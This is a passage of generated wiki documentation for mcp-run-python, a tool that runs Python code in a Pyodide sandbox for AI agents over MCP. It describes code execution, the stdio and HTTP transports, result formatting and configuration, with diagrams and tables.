3. **Virtual Filesystem**: Creates `/tmp/mcp_run_python` directory at [mcp_run_python/deno/src/runCode.ts:115-121]() and writes the inlined Python preparation code
4. **Lazy Initialization**: The `prepPromise` is cached at [mcp_run_python/deno/src/runCode.ts:40-42](), allowing multiple `run()` calls to reuse the same Pyodide instance

Sources: [mcp_run_python/deno/src/runCode.ts:84-132]()

### Code Execution

The `run()` method at [mcp_run_python/deno/src/runCode.ts:24-82]() executes Python code:

```mermaid
flowchart TB
    Start["run() called"]
    CheckPyodide{"Pyodide<br/>initialized?"}
    InitPyodide["Wait for prepEnv()"]
    CheckPrepStatus{"Prepare<br/>status OK?"}
    ReturnInstallError["Return RunError<br/>status: 'install-error'"]
    
    CheckFile{"file<br/>provided?"}
    RunCode["pyodide.runPythonAsync()<br/>runCode.ts:59-62"]
    Success["Return RunSuccess<br/>runCode.ts:63-67"]
    CatchError["catch(err)<br/>runCode.ts:68-74"]
    ReturnRunError["Return RunError<br/>status: 'run-error'"]
    NoopSuccess["Return RunSuccess<br/>returnValueJson: null<br/>runCode.ts:76-80"]
    
    Start --> CheckPyodide
    CheckPyodide -->|No| InitPyodide
    CheckPyodide -->|Yes| CheckPrepStatus
    InitPyodide --> CheckPrepStatus
    
    CheckPrepStatus -->|Error| ReturnInstallError
    CheckPrepStatus -->|Success| CheckFile
    
    CheckFile -->|Yes| RunCode
    CheckFile -->|No| NoopSuccess
    
    RunCode --> Success
    RunCode --> CatchError
    CatchError --> ReturnRunError
```

The `runPythonAsync()` call at [mcp_run_python/deno/src/runCode.ts:59-62]() includes:

- **globals**: Converted to Python dict using `pyodide.toPy()`, with `__name__: '__main__'` added
- **filename**: Used for error tracebacks (typically `"main.py"`)

The return value is serialized via `preparePyEnv.dump_json()` at [mcp_run_python/deno/src/runCode.ts:66](), which handles NumPy arrays and Pyodide FFI objects using custom fallback logic implemented in the embedded Python code.

Sources: [mcp_run_python/deno/src/runCode.ts:24-82]()

## HTTP Server Implementations

The runtime supports two HTTP server modes for remote access, both using `StreamableHTTPServerTransport` from the MCP SDK.

### Stateless Mode

The `createStatelessHttpServer()` function at [mcp_run_python/deno/src/main.ts:181-212]() creates a fresh MCP server and transport for each request:

```mermaid
sequenceDiagram
    participant Client
    participant HTTPServer["http.createServer()"]
    participant Handler["Request Handler"]
    participant McpServer["createServer()"]
    participant Transport["StreamableHTTPServerTransport"]
    
    Client->>HTTPServer: POST /mcp
    HTTPServer->>Handler: (req, res)
    
    Handler->>McpServer: createServer(deps, returnMode)
    McpServer-->>Handler: New server instance
    
    Handler->>Transport: new StreamableHTTPServerTransport({<br/>sessionIdGenerator: undefined})
    Note over Transport: No session tracking<br/>in stateless mode
    
    Handler->>McpServer: connect(transport)
    Handler->>Handler: await httpGetBody(req)
    Handler->>Transport: handleRequest(req, res, body)
    
    Note over Client,Transport: Request processed,<br/>response sent
    
    Handler->>Transport: close()
    Handler->>McpServer: close()
```

Each request is completely independent, with no session state maintained between requests. This simplifies deployment but prevents server-to-client notifications.

Sources: [mcp_run_python/deno/src/main.ts:181-212]()

### Stateful Mode

The `createStatefulHttpServer()` function at [mcp_run_python/deno/src/main.ts:214-291]() maintains session state across requests:

```mermaid
stateDiagram-v2
    [*] --> ServerStart: createStatefulHttpServer()
    ServerStart --> CreateMcpServer: Initialize once
    CreateMcpServer --> WaitingForInit
    
    WaitingForInit --> InitRequest: POST /mcp<br/>(no session ID)
    InitRequest --> ValidateInit: Check isInitializeRequest()
    ValidateInit --> CreateTransport: Valid
    ValidateInit --> RejectRequest: Invalid
    
    CreateTransport --> GenerateSession: new StreamableHTTPServerTransport({<br/>sessionIdGenerator: randomUUID})
    GenerateSession --> StoreTransport: onsessioninitialized callback
    StoreTransport --> ConnectTransport: mcpServer.connect(transport)
    ConnectTransport --> HandleInit: handleRequest(req, res, body)
    HandleInit --> ActiveSession
    
    ActiveSession --> SubsequentRequest: POST /mcp<br/>(with session ID)
    SubsequentRequest --> LookupTransport: transports[sessionId]
    LookupTransport --> HandleRequest: handleRequest(req, res, body)
    HandleRequest --> ActiveSession
    
    ActiveSession --> GetNotifications: GET /mcp<br/>(with session ID)
    GetNotifications --> HandleGet: handleRequest(req, res)
    HandleGet --> ActiveSession
    
    ActiveSession --> DeleteSession: DELETE /mcp<br/>(with session ID)
    DeleteSession --> CleanupTransport: handleRequest(req, res)
    CleanupTransport --> [*]
    
    RejectRequest --> [*]
```

Key features:

1. **Session Management**: The `transports` dictionary at [mcp_run_python/deno/src/main.ts:218]() maps session IDs to transport instances
2. **UUID Generation**: Uses `randomUUID()` from `node:crypto` at [mcp_run_python/deno/src/main.ts:6,257]()
3. **Initialization Detection**: Validates first request using `isInitializeRequest()` at [mcp_run_python/deno/src/main.ts:254]()
4. **Cleanup Handler**: The `onclose` callback at [mcp_run_python/deno/src/main.ts:265-269]() removes transports from the map
5. **HTTP Methods**: Supports POST (requests), GET (notifications), and DELETE (termination) at [mcp_run_python/deno/src/main.ts:244-289]()

Sources: [mcp_run_python/deno/src/main.ts:214-291]()

## Result Formatting

Results are formatted in either XML or JSON format before being returned to clients.

### XML Formatting

The `asXml()` function at [mcp_run_python/deno/src/runCode.ts:156-176]() generates structured XML:

```xml
<status>success</status>
<output>
Line 1 of output
Line 2 of output
</output>
<return_value>
{"result": "json serialized value"}
</return_value>
```

For errors:

```xml
<status>install-error</status>
<output>
Error messages from installation
</output>
<error>
Formatted error traceback
</error>
```

The `escapeClosing()` helper at [mcp_run_python/deno/src/runCode.ts:189-195]() prevents XML injection by escaping any closing tags that appear in the content.

Sources: [mcp_run_python/deno/src/runCode.ts:156-195]()

### JSON Formatting

The `asJson()` function at [mcp_run_python/deno/src/runCode.ts:178-187]() returns a simpler structure:

```json
{
  "status": "success",
  "output": ["Line 1", "Line 2"],
  "return_value": {"result": "parsed json object"}
}
```

For errors:

```json
{
  "status": "run-error",
  "output": ["Error messages"],
  "error": "Formatted error traceback"
}
```

The `return_value` is parsed from JSON at [mcp_run_python/deno/src/runCode.ts:182](), unlike the XML format which embeds it as a string.

Sources: [mcp_run_python/deno/src/runCode.ts:178-187]()

## Configuration and Dependencies

### Deno Configuration

The [mcp_run_python/deno/deno.jsonc:1-30]() file configures the Deno runtime:

| Setting | Value | Purpose |
|---------|-------|---------|
| `nodeModulesDir` | `"auto"` | Automatically creates `node_modules` for npm packages |
| `compilerOptions.noUncheckedIndexedAccess` | `true` | Strict type checking for array/object access |
| `fmt.lineWidth` | `120` | Code formatting line width |
| `fmt.semiColons` | `false` | No automatic semicolons |
| `fmt.singleQuote` | `true` | Use single quotes for strings |

### Dependency Imports

The `imports` section at [mcp_run_python/deno/deno.jsonc:17-23]() defines external dependencies:

```mermaid
graph LR
    subgraph NPM["NPM Packages"]
        MCP["@modelcontextprotocol/sdk<br/>^1.17.5"]
        Pyodide["pyodide<br/>0.28.2"]
        Zod["zod<br/>^3.24.4"]
    end
    
    subgraph JSR["JSR Packages"]
        StdCLI["@std/cli<br/>^1.0.15"]
        StdPath["@std/path<br/>^1.0.8"]
    end
    
    Runtime["Deno Runtime"]
    
    MCP --> Runtime
    Pyodide --> Runtime
    Zod --> Runtime
    StdCLI --> Runtime
    StdPath --> Runtime
```

- **@modelcontextprotocol/sdk**: MCP protocol implementation with server transports
- **pyodide**: WebAssembly Python runtime (version pinned to 0.28.2)
- **zod**: Runtime schema validation for tool inputs
- **@std/cli**: Command-line argument parsing
- **@std/path**: Path manipulation utilities

The `nodeModulesDir: "auto"` setting ensures npm packages are properly resolved and cached in the `node_modules` directory, which is required for some Node.js compatibility layers.

Sources: [mcp_run_python/deno/deno.jsonc:1-30]()

### Tasks

The configuration defines development tasks at [mcp_run_python/deno/deno.jsonc:11-16]():

| Task | Command | Purpose |
|------|---------|---------|
| `dev` | `deno run -N -R=node_modules -W=node_modules src/main.ts` | Development execution with network and file access |
| `lint` | `deno lint` | Run linter on TypeScript source |
| `typecheck` | `deno check src` | Type check without execution |
| `format` | `deno fmt` | Auto-format code |

The `dev` task permissions:
- `-N`: Allow all network access (required for Pyodide CDN downloads)
- `-R=node_modules`: Read access to node_modules directory
- `-W=node_modules`: Write access to node_modules directory

Sources: [mcp_run_python/deno/deno.jsonc:11-16]()

---

# Page: Communication Transports

# Communication Transports

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [mcp_run_python/deno/src/main.ts](mcp_run_python/deno/src/main.ts)
- [mcp_run_python/main.py](mcp_run_python/main.py)

</details>



This document describes the three communication transport mechanisms supported by `mcp-run-python` for connecting clients to the MCP server. The system implements the Model Context Protocol over different underlying transports to support various deployment scenarios, from local subprocess execution to remote HTTP-based services.

For information about the MCP protocol itself and the `run_python_code` tool, see [MCP Protocol Integration](#5.5). For details on the Deno server implementation, see [Deno/TypeScript Runtime](#5.3).

## Transport Types Overview

The system supports three distinct transport mechanisms, each optimized for different use cases:

| Transport | Class | Session Management | Server-to-Client Notifications | Primary Use Case |
|-----------|-------|-------------------|-------------------------------|------------------|
| `stdio` | `StdioServerTransport` | Process-based | Yes | Local subprocess execution |
| `streamable_http` | `StreamableHTTPServerTransport` | Session IDs + storage | Yes | Network-based with state |
| `streamable_http_stateless` | `StreamableHTTPServerTransport` | None | No | Simple HTTP endpoint |

Sources: [mcp_run_python/deno/src/main.ts:8-9](), [README.md:63-73]()

### Transport Architecture

```mermaid
graph TB
    subgraph "Client Layer"
        LocalClient["Local Client<br/>(Python/AI Agent)"]
        RemoteClient["Remote Client<br/>(HTTP)"]
    end
    
    subgraph "Transport Selection"
        ModeSelector["Mode Argument<br/>stdio | streamable_http | streamable_http_stateless"]
    end
    
    subgraph "Transport Implementations"
        StdioTransport["StdioServerTransport<br/>process stdin/stdout"]
        HTTPStateful["StreamableHTTPServerTransport<br/>transports map with session IDs"]
        HTTPStateless["StreamableHTTPServerTransport<br/>new server per request"]
    end
    
    subgraph "MCP Server Core"
        McpServer["McpServer<br/>createServer()"]
        RunPythonTool["run_python_code tool<br/>registerTool()"]
    end
    
    LocalClient --> ModeSelector
    RemoteClient --> ModeSelector
    
    ModeSelector -->|"args[0] === 'stdio'"| StdioTransport
    ModeSelector -->|"args[0] === 'streamable_http'"| HTTPStateful
    ModeSelector -->|"args[0] === 'streamable_http_stateless'"| HTTPStateless
    
    StdioTransport --> McpServer
    HTTPStateful --> McpServer
    HTTPStateless --> McpServer
    
    McpServer --> RunPythonTool
```

Sources: [mcp_run_python/deno/src/main.ts:20-59](), [mcp_run_python/deno/src/main.ts:64-125]()

## Stdio Transport

The `stdio` transport uses process standard input and output streams for communication. This is the most common transport for local execution where the MCP server runs as a subprocess.

### Implementation

The stdio transport is initialized through `runStdio()`:

```mermaid
sequenceDiagram
    participant Client as "Client Process"
    participant Main as "main() function"
    participant RunStdio as "runStdio()"
    participant CreateServer as "createServer()"
    participant StdioTransport as "StdioServerTransport"
    participant McpServer as "McpServer"
    
    Client->>Main: spawn deno with args[0]='stdio'
    Main->>RunStdio: await runStdio(deps, returnMode)
    RunStdio->>CreateServer: createServer(deps, returnMode)
    CreateServer-->>RunStdio: mcpServer instance
    RunStdio->>StdioTransport: new StdioServerTransport()
    StdioTransport-->>RunStdio: transport instance
    RunStdio->>McpServer: await mcpServer.connect(transport)
    
    Note over StdioTransport,McpServer: Server reads from stdin,<br/>writes to stdout
    
    loop Message Exchange
        Client->>StdioTransport: JSON-RPC message via stdin
        StdioTransport->>McpServer: handle request
        McpServer-->>StdioTransport: response
        StdioTransport-->>Client: JSON-RPC response via stdout
    end
```

The implementation is straightforward:

- [mcp_run_python/deno/src/main.ts:296-300]() - The `runStdio()` function creates an `McpServer` instance, initializes a `StdioServerTransport`, and connects them together.
- The transport automatically reads JSON-RPC messages from `stdin` and writes responses to `stdout`.
- The process remains alive until the client closes the connection or terminates the subprocess.

### Use Cases

Stdio transport is ideal for:
- **Local subprocess execution** - Python applications using `subprocess.Popen` or `MCPServerStdio`
- **AI agent integration** - Frameworks like Pydantic AI that spawn subprocesses
- **CLI tools** - Command-line interfaces that need bi-directional communication
- **Development/debugging** - Easy to test with manual stdin/stdout manipulation

Sources: [mcp_run_python/deno/src/main.ts:296-300](), [mcp_run_python/main.py:22-67]()

## HTTP Stateful Transport

The `streamable_http` mode provides an HTTP-based transport with session management. This enables network-based communication while maintaining state across multiple requests.

### Session Management Architecture

```mermaid
graph TB
    subgraph "Client Sessions"
        Client1["Client 1<br/>session-id: uuid-1"]
        Client2["Client 2<br/>session-id: uuid-2"]
    end
    
    subgraph "HTTP Server"
        CreateStateful["createStatefulHttpServer()"]
        TransportsMap["transports: {[sessionId: string]: Transport}"]
        McpServerSingleton["Single McpServer instance<br/>shared across sessions"]
    end
    
    subgraph "Transport Instances"
        Transport1["StreamableHTTPServerTransport<br/>sessionId: uuid-1"]
        Transport2["StreamableHTTPServerTransport<br/>sessionId: uuid-2"]
    end
    
    Client1 -->|"POST /mcp<br/>mcp-session-id header"| CreateStateful
    Client2 -->|"POST /mcp<br/>mcp-session-id header"| CreateStateful
    
    CreateStateful --> TransportsMap
    TransportsMap --> Transport1
    TransportsMap --> Transport2
    
    Transport1 --> McpServerSingleton
    Transport2 --> McpServerSingleton
```

The stateful implementation maintains a map of `StreamableHTTPServerTransport` instances keyed by session ID:

- [mcp_run_python/deno/src/main.ts:214-291]() - `createStatefulHttpServer()` creates a single `McpServer` instance and a `transports` map to store transport instances by session ID.
- [mcp_run_python/deno/src/main.ts:244-278]() - When a `POST /mcp` request arrives:
  - If it has an existing session ID and matching transport, reuse that transport
  - If it's an initialization request (detected via `isInitializeRequest()`), create a new transport with a generated UUID
  - Otherwise, return a 400 error
- [mcp_run_python/deno/src/main.ts:256-262]() - New transports use `randomUUID()` for session IDs and register themselves in the `transports` map via `onsessioninitialized` callback
- [mcp_run_python/deno/src/main.ts:264-269]() - The `onclose` handler removes transports from the map when sessions end

Sources: [mcp_run_python/deno/src/main.ts:214-291](), [mcp_run_python/deno/src/main.ts:6]()

### HTTP Endpoint Handling

The stateful HTTP server supports three endpoints:

| Method | Path | Purpose | Session Required |
|--------|------|---------|------------------|
| `POST` | `/mcp` | Send MCP requests | Yes (or initialization) |
| `GET` | `/mcp` | Receive server-to-client notifications | Yes |
| `DELETE` | `/mcp` | Terminate session | Yes |

```mermaid
sequenceDiagram
    participant Client
    participant HTTPServer as "HTTP Server"
    participant Transport as "StreamableHTTPServerTransport"
    participant McpServer
    
    Note over Client,McpServer: Session Initialization
    Client->>HTTPServer: POST /mcp (initialize request, no session-id)
    HTTPServer->>Transport: new StreamableHTTPServerTransport(sessionIdGenerator)
    Transport-->>HTTPServer: transport with new session ID
    HTTPServer->>McpServer: connect(transport)
    HTTPServer->>Transport: handleRequest(req, res, body)
    Transport-->>Client: Response with mcp-session-id header
    
    Note over Client,McpServer: Subsequent Requests
    loop Multiple Requests
        Client->>HTTPServer: POST /mcp (with mcp-session-id header)
        HTTPServer->>Transport: Retrieve from transports map
        HTTPServer->>Transport: handleRequest(req, res, body)
        Transport->>McpServer: Process request
        McpServer-->>Transport: Response
        Transport-->>Client: HTTP response
    end
    
    Note over Client,McpServer: Server-to-Client Notifications
    Client->>HTTPServer: GET /mcp (with mcp-session-id header)
    HTTPServer->>Transport: handleRequest(req, res)
    Transport-->>Client: Notification or long-poll
    
    Note over Client,McpServer: Session Termination
    Client->>HTTPServer: DELETE /mcp (with mcp-session-id header)
    HTTPServer->>Transport: handleRequest(req, res)
    Transport->>Transport: onclose() → delete from map
    Transport-->>Client: Confirmation
```

Sources: [mcp_run_python/deno/src/main.ts:220-290](), [mcp_run_python/deno/src/main.ts:232-241]()

### Use Cases

Stateful HTTP transport is ideal for:
- **Remote execution** - Clients connecting over a network
- **Long-running sessions** - Multiple code executions with shared state
- **Server notifications** - Scenarios where the server needs to push messages to clients
- **Web applications** - Browser-based clients that need persistent sessions

Sources: [README.md:67-69]()

## HTTP Stateless Transport

The `streamable_http_stateless` mode provides a simpler HTTP transport without session management. Each request creates a new `McpServer` and `StreamableHTTPServerTransport` instance.

### Implementation

```mermaid
sequenceDiagram
    participant Client
    participant HTTPServer as "HTTP Server"
    participant Handler as "Request Handler"
    participant CreateServer as "createServer()"
    participant Transport as "StreamableHTTPServerTransport"
    participant McpServer
    
    loop Each Request
        Client->>HTTPServer: POST /mcp
        HTTPServer->>Handler: async request handler
        Handler->>CreateServer: createServer(deps, returnMode)
        CreateServer-->>Handler: new mcpServer
        Handler->>Transport: new StreamableHTTPServerTransport(sessionIdGenerator: undefined)
        Transport-->>Handler: transport
        Handler->>McpServer: await connect(transport)
        Handler->>Transport: await handleRequest(req, res, body)
        Transport->>McpServer: Process request
        McpServer-->>Transport: Response
        Transport-->>Client: HTTP response
        Handler->>Transport: transport.close()
        Handler->>McpServer: mcpServer.close()
    end
```

Key differences from stateful mode:

- [mcp_run_python/deno/src/main.ts:181-212]() - `createStatelessHttpServer()` creates a new server for each request instead of reusing one.
- [mcp_run_python/deno/src/main.ts:191-194]() - `StreamableHTTPServerTransport` is initialized with `sessionIdGenerator: undefined` to disable session management.
- [mcp_run_python/deno/src/main.ts:196-199]() - The `res.on('close')` handler cleans up both the transport and server after the response completes.
- [mcp_run_python/deno/src/main.ts:185-188]() - Only the `/mcp` POST endpoint is supported; no session-based GET or DELETE.

Sources: [mcp_run_python/deno/src/main.ts:181-212]()

### Limitations

The stateless mode has several constraints:
- **No server-to-client notifications** - No persistent connection for the server to push messages
- **No shared state** - Each request starts fresh with no memory of previous requests
- **Higher overhead** - Creating and destroying server instances for each request
- **Single endpoint** - Only supports `POST /mcp`

Sources: [README.md:70-71]()

### Use Cases

Stateless HTTP transport is ideal for:
- **Simple REST-like APIs** - One-shot code execution requests
- **Serverless deployments** - Functions-as-a-Service where state is not preserved
- **Load-balanced services** - Multiple server instances without session affinity
- **Minimal infrastructure** - No need for session storage or management

Sources: [README.md:70-71]()

## Transport Selection and Configuration

### Mode Selection

The transport mode is selected via command-line arguments when spawning the Deno subprocess:

```mermaid
graph LR
    subgraph "Python Layer"
        PrepareEnv["prepare_deno_env()<br/>or<br/>async_prepare_deno_env()"]
        DenoRunArgs["_deno_run_args()"]
    end
    
    subgraph "Deno Layer"
        MainFunction["main()"]
        ParseArgs["parseArgs()"]
        RunStdio["runStdio()"]
        RunStreamable["runStreamableHttp()"]
    end
    
    PrepareEnv -->|"mode parameter"| DenoRunArgs
    DenoRunArgs -->|"DenoEnv.args"| MainFunction
    MainFunction --> ParseArgs
    
    ParseArgs -->|"args[0] === 'stdio'"| RunStdio
    ParseArgs -->|"args[0] === 'streamable_http'"| RunStreamable
    ParseArgs -->|"args[0] === 'streamable_http_stateless'"| RunStreamable
```

Sources: [mcp_run_python/main.py:180-205](), [mcp_run_python/deno/src/main.ts:20-59]()

### Configuration Parameters

The Python layer constructs Deno command-line arguments based on the mode:

**Dependency Installation Phase** ([mcp_run_python/main.py:165-177]()):
```
deno run
  --allow-net
  --allow-read=./node_modules
  --allow-write=./node_modules
  --node-modules-dir=auto
  src/main.ts
  noop
  --deps=<comma-separated-list>
```

**Execution Phase** ([mcp_run_python/main.py:180-205]()):
```
deno run
  [--allow-net]                    # if allow_networking=True
  --allow-read=./node_modules
  --node-modules-dir=auto
  src/main.ts
  <mode>                           # stdio | streamable_http | streamable_http_stateless
  --return-mode=<xml|json>
  [--deps=<comma-separated-list>]
  [--port=<port>]                  # only for HTTP modes
```

Sources: [mcp_run_python/main.py:165-205]()

### Python API Configuration

The `run_mcp_server()` function provides a high-level interface:

| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| `mode` | `Mode` | Required | `'stdio'`, `'streamable_http'`, `'streamable_http_stateless'`, or `'example'` |
| `http_port` | `int \| None` | `None` | Port for HTTP modes (required for HTTP, ignored for stdio) |
| `dependencies` | `list[str] \| None` | `None` | Python packages to install |
| `return_mode` | `Literal['json', 'xml']` | `'xml'` | Format for tool results |
| `deps_log_handler` | `LogHandler \| None` | `None` | Callback for dependency installation logs |
| `allow_networking` | `bool` | `True` | Whether to grant `--allow-net` permission |
| `verbose` | `bool` | `False` | Log Deno output to console |

Sources: [mcp_run_python/main.py:22-67]()

## Implementation Details

### HTTP Utility Functions

The Deno layer provides helper functions for HTTP request/response handling:

- [mcp_run_python/deno/src/main.ts:130-135]() - `httpGetUrl()` constructs URL from request
- [mcp_run_python/deno/src/main.ts:137-149]() - `httpGetBody()` reads and parses JSON request body asynchronously
- [mcp_run_python/deno/src/main.ts:151-155]() - `httpSetTextResponse()` sends plain text responses
- [mcp_run_python/deno/src/main.ts:157-169]() - `httpSetJsonResponse()` sends JSON-RPC error responses

Sources: [mcp_run_python/deno/src/main.ts:127-169]()

### Error Handling

Each transport implements error handling appropriate to its communication model:

**Stdio Transport**:
- Errors in tool execution are returned as MCP error responses
- Process termination closes the transport gracefully
- No explicit error responses needed at the transport level

**HTTP Transports**:
- [mcp_run_python/deno/src/main.ts:206-210]() - Stateless mode catches errors and returns 500 status with JSON-RPC error structure
- [mcp_run_python/deno/src/main.ts:234-236]() - Stateful mode validates session IDs and returns 400 for invalid sessions
- [mcp_run_python/deno/src/main.ts:273-275]() - Stateful mode returns 400 for requests without valid session context
- [mcp_run_python/deno/src/main.ts:285-289]() - Path matching returns 404 for invalid paths, 405 for invalid methods

Sources: [mcp_run_python/deno/src/main.ts:181-291]()

### Server Lifecycle

The lifecycle differs significantly between transport types:

**Stdio**:
- Server runs until stdin closes or process terminates
- Single server instance per process
- Cleanup is automatic on process exit

**HTTP Stateful**:
- Server starts on first request and runs indefinitely
- Single `McpServer` instance serves all sessions
- Multiple `StreamableHTTPServerTransport` instances in the `transports` map
- Sessions removed from map when client sends DELETE or connection closes

**HTTP Stateless**:
- New server instance created and destroyed per request
- No persistent state between requests
- Immediate cleanup after response sent

Sources: [mcp_run_python/deno/src/main.ts:174-300]()

### Transport-Specific Dependencies

Both HTTP transports depend on Node.js compatibility:

- [mcp_run_python/deno/src/main.ts:2]() - Node types referenced for TypeScript
- [mcp_run_python/deno/src/main.ts:5]() - `http` module from Node.js
- [mcp_run_python/deno/src/main.ts:6]() - `randomUUID` from Node.js crypto
- [mcp_run_python/deno/src/main.ts:16]() - `Buffer` from Node.js for body parsing

The stdio transport uses pure Deno APIs:
- [mcp_run_python/deno/src/main.ts:8]() - `StdioServerTransport` from MCP SDK

Sources: [mcp_run_python/deno/src/main.ts:1-16]()

---

# Page: MCP Protocol Integration

# MCP Protocol Integration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/deno/src/main.ts](mcp_run_python/deno/src/main.ts)
- [tests/test_mcp_servers.py](tests/test_mcp_servers.py)

</details>



## Purpose and Scope

This document explains how the Model Context Protocol (MCP) enables communication between the Python orchestration layer and the Deno/TypeScript runtime in mcp-run-python. It covers the transport mechanisms (stdio and HTTP), server setup, tool registration, client integration, and message flow patterns.

For details on the Python orchestration layer that prepares the Deno environment, see [Python Orchestration Layer](#4.2). For implementation details of the MCP server itself, see [MCP Server Implementation](#5.4).

## MCP Protocol Overview

The Model Context Protocol is used as the communication layer between client applications and the Python execution environment. The protocol provides:

- **Standardized messaging**: JSON-RPC 2.0 based message format
- **Tool registration**: Expose Python execution as a callable tool
- **Multiple transports**: Support for stdio (subprocess) and HTTP (remote) communication
- **Logging integration**: Structured logging from server to client
- **Session management**: Stateful connections with session IDs (HTTP mode)

The implementation uses the `@modelcontextprotocol/sdk` TypeScript package for server-side functionality and the Python `mcp` package for client-side integration.

**MCP Protocol Stack**

```mermaid
graph TB
    subgraph "Application Layer"
        Tool["run_python_code tool"]
    end
    
    subgraph "MCP Protocol Layer"
        Server["McpServer"]
        Session["ClientSession"]
        Messages["JSON-RPC Messages"]
    end
    
    subgraph "Transport Layer"
        Stdio["StdioServerTransport"]
        HTTP["StreamableHTTPServerTransport"]
    end
    
    subgraph "Physical Layer"
        StdioPipes["stdin/stdout pipes"]
        HTTPServer["HTTP POST/GET/DELETE"]
    end
    
    Tool --> Server
    Session --> Messages
    Server --> Messages
    
    Messages --> Stdio
    Messages --> HTTP
    
    Stdio --> StdioPipes
    HTTP --> HTTPServer
```

Sources: [mcp_run_python/deno/src/main.ts:8-12]()

## Transport Mechanisms

mcp-run-python supports two transport mechanisms for MCP communication:

| Transport | Use Case | Connection Type | Session Management |
|-----------|----------|-----------------|-------------------|
| `stdio` | Subprocess communication, local execution | Bidirectional pipes | Implicit (process lifetime) |
| `streamable_http` | Remote access, web services | HTTP requests | Explicit (session IDs) |

### Transport Selection

The transport mode is selected via command-line argument when starting the Deno process:

```
deno run main.ts stdio              # Use stdio transport
deno run main.ts streamable_http    # Use HTTP transport
```

Both transports expose identical functionality but differ in their connection semantics and session management.

Sources: [mcp_run_python/deno/src/main.ts:20-55]()

## Server-Side Implementation

### Server Creation

The MCP server is created in the `createServer()` function, which registers the server metadata and capabilities:

```mermaid
graph LR
    createServer["createServer()"] --> McpServer["McpServer instance"]
    McpServer --> ServerInfo["name: 'MCP Run Python'<br/>version: '0.0.13'"]
    McpServer --> Capabilities["capabilities.logging"]
    McpServer --> ToolReg["registerTool('run_python_code')"]
    
    ToolReg --> Schema["Input schema (zod)"]
    ToolReg --> Handler["Async execution handler"]
    
    Handler --> RunCode["RunCode.run()"]
    RunCode --> Result["Format as XML/JSON"]
```

The server declares logging capabilities and registers a single tool for Python code execution.

Sources: [mcp_run_python/deno/src/main.ts:60-121]()

### Tool Registration

The `run_python_code` tool is registered with the following schema:

| Parameter | Type | Required | Description |
|-----------|------|----------|-------------|
| `python_code` | string | Yes | Python code to execute |
| `global_variables` | object | No | Dictionary of global variables for execution context |

**Tool Schema Definition**

```mermaid
graph TB
    Tool["run_python_code"]
    
    Tool --> Input["inputSchema"]
    Input --> PythonCode["python_code: z.string()"]
    Input --> GlobalVars["global_variables: z.record(z.string(), z.any())"]
    
    Tool --> Handler["async handler function"]
    Handler --> Execute["runCode.run(deps, logger, code, globals)"]
    Execute --> Format["Format result as XML or JSON"]
    Format --> Return["Return TextContent"]
```

The tool handler is an async function that:
1. Receives `python_code` and optional `global_variables` parameters
2. Executes the code via `RunCode.run()` with logging callbacks
3. Formats the result as XML or JSON based on `returnMode` setting
4. Returns the result wrapped in MCP `TextContent`

Sources: [mcp_run_python/deno/src/main.ts:89-119]()

### Logging Integration

The server implements MCP's logging protocol to stream execution logs to clients:

```mermaid
sequenceDiagram
    participant Client
    participant Server as McpServer
    participant Handler as Tool Handler
    participant RunCode
    
    Client->>Server: Set logging level (SetLevelRequest)
    Server->>Server: Store setLogLevel
    
    Client->>Server: call_tool('run_python_code')
    Server->>Handler: Invoke handler
    Handler->>RunCode: run(deps, logCallback, ...)
    
    loop During Execution
        RunCode->>Handler: logCallback(level, data)
        Handler->>Handler: Check if level >= setLogLevel
        alt Level is high enough
            Handler->>Server: sendLoggingMessage({level, data})
            Server-->>Client: LoggingMessageNotification
        end
    end
    
    RunCode-->>Handler: Execution result
    Handler-->>Server: TextContent response
    Server-->>Client: Tool response
```

The logging system filters messages based on the client-requested log level, which defaults to `'emergency'` (effectively disabled) until the client calls `set_logging_level()`.

Sources: [mcp_run_python/deno/src/main.ts:82-114](), [mcp_run_python/deno/src/main.ts:304-313]()

## Stdio Transport

The stdio transport uses standard input/output streams for bidirectional communication between the client process and the Deno server process.

**Stdio Transport Flow**

```mermaid
graph LR
    subgraph "Python Process"
        Client["ClientSession"]
        StdioClient["stdio_client()"]
    end
    
    subgraph "Deno Process"
        StdioTransport["StdioServerTransport"]
        McpServer["McpServer"]
    end
    
    Client --> StdioClient
    StdioClient -->|stdin| StdioTransport
    StdioTransport -->|stdout| StdioClient
    
    StdioTransport <--> McpServer
```

### Server Implementation

The stdio server is initialized with minimal setup:

```typescript
async function runStdio(deps: string[], returnMode: string) {
  const mcpServer = createServer(deps, returnMode)
  const transport = new StdioServerTransport()
  await mcpServer.connect(transport)
}
```

The transport automatically handles JSON-RPC message serialization/deserialization over stdin/stdout.

Sources: [mcp_run_python/deno/src/main.ts:252-259]()

### Client Usage

Python clients connect using the `stdio_client` context manager:

```python
server_params = StdioServerParameters(
    command='deno',
    args=env.args,
    cwd=env.cwd
)

async with stdio_client(server_params) as (read, write):
    async with ClientSession(read, write) as session:
        await session.initialize()
        result = await session.call_tool('run_python_code', {'python_code': code})
```

Sources: [tests/test_mcp_servers.py:32-36](), [mcp_run_python/code_sandbox.py:75-87]()

## HTTP Transport

The HTTP transport uses a streamable HTTP protocol for stateful communication with explicit session management.

**HTTP Transport Architecture**

```mermaid
graph TB
    subgraph "Client Side"
        HTTPClient["streamablehttp_client()"]
        Session["ClientSession"]
    end
    
    subgraph "HTTP Server (Node.js)"
        Server["http.createServer()"]
        Router["Request Router"]
    end
    
    subgraph "Transport Layer"
        Transport["StreamableHTTPServerTransport"]
        SessionStore["transports[sessionId]"]
    end
    
    subgraph "MCP Layer"
        McpServer["McpServer"]
    end
    
    HTTPClient --> Server
    Server --> Router
    
    Router -->|POST /mcp| InitOrRequest["Init or Request Handler"]
    Router -->|GET /mcp| Notifications["Notification Handler"]
    Router -->|DELETE /mcp| Termination["Termination Handler"]
    
    InitOrRequest --> Transport
    Notifications --> Transport
    Termination --> Transport
    
    Transport <--> SessionStore
    Transport <--> McpServer
```

### HTTP Endpoints

The HTTP server implements three endpoints:

| Method | Path | Purpose | Session ID Required |
|--------|------|---------|-------------------|
| POST | `/mcp` | Initialize session or send request | No (init) / Yes (request) |
| GET | `/mcp` | Receive server-to-client notifications | Yes |
| DELETE | `/mcp` | Terminate session | Yes |

Sources: [mcp_run_python/deno/src/main.ts:199-244]()

### Session Management

**Session Lifecycle**

```mermaid
stateDiagram-v2
    [*] --> NoSession: Client connects
    
